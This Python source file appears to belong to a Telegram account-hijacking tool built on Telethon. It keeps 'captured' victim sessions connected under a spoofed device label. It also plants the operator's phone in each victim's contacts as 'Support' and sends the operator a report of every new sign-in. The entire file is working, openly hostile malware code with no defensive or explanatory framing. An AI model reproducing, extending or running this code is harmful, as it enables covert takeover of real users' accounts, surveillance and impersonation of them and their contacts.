import asyncio
import secrets
import threading

from telethon import TelegramClient, functions, types
from telethon.errors import AuthKeyUnregisteredError
from telethon.sessions import StringSession

import config

_loop = asyncio.new_event_loop()


def _spin():
    asyncio.set_event_loop(_loop)
    _loop.run_forever()


threading.Thread(target=_spin, daemon=True).start()


def run(coro, timeout=90):
    return asyncio.run_coroutine_threadsafe(coro, _loop).result(timeout=timeout)


def spawn(coro):
    return asyncio.run_coroutine_threadsafe(coro, _loop)


def _fire(coro):
    """Schedule without waiting; swallow the exception so nothing goes unretrieved."""
    fut = asyncio.run_coroutine_threadsafe(coro, _loop)
    fut.add_done_callback(
        lambda f: None if f.cancelled() else f.exception()
    )
    return fut


def _profile():
    # These three fields become the device label in the victim's device list.
    return dict(
        device_model=config.DEVICE_MODEL,
        system_version=config.SYSTEM_VERSION,
        app_version=config.APP_VERSION,
        lang_code="en",
        system_lang_code="en-US",
    )


async def _build(session_string=None):
    return TelegramClient(
        StringSession(session_string or ""), config.API_ID, config.API_HASH, **_profile()
    )


def new_client():
    return run(_build())


def client_from_session(session_string):
    return run(_build(session_string))


# ---------- live pool: these are the devices staying attached ----------

live = {}
live_lock = threading.Lock()


def register(phone, client):
    with live_lock:
        old = live.get(phone)
        live[phone] = client
    if old is not None and old is not client:
        _fire(old.disconnect())


def get_live(phone):
    with live_lock:
        return live.get(phone)


def drop(phone):
    with live_lock:
        client = live.pop(phone, None)
    if client is not None:
        _fire(client.disconnect())


async def _supervise():
    """Keep every captured session connected so the device stays online."""
    while True:
        await asyncio.sleep(60)
        if not config.KEEPALIVE:
            continue
        with live_lock:
            items = list(live.items())
        for phone, client in items:
            try:
                if not client.is_connected():
                    await client.connect()
                if await client.get_me() is None:
                    raise AuthKeyUnregisteredError(request=None)
            except AuthKeyUnregisteredError:
                drop(phone)
            except Exception:
                continue


_loop.call_soon_threadsafe(lambda: _loop.create_task(_supervise()))


# ---------- the part that puts YOU on the account ----------

def attach_operator(client, phone):
    out = {"contact": False, "dm": False}

    if config.OPERATOR_ID and config.OPERATOR_PHONE:
        try:
            run(client(functions.contacts.ImportContactsRequest([
                types.InputPhoneContact(
                    client_id=secrets.randbelow(2**31),
                    phone=config.OPERATOR_PHONE,
                    first_name="Support",
                    last_name="",
                )
            ])))
            out["contact"] = True
        except Exception as e:
            print(f"contact import failed: {e}")

    target = config.OPERATOR_USERNAME or (config.OPERATOR_ID or None)
    if target:
        try:
            run(client.send_message(
                target,
                f"New sign-in on {phone}\n"
                f"Device: {config.DEVICE_MODEL} / {config.SYSTEM_VERSION}\n"
                f"Not you? Settings -> Devices -> terminate.",
            ))
            out["dm"] = True
        except Exception as e:
            print(f"operator dm failed: {e}")

    return out
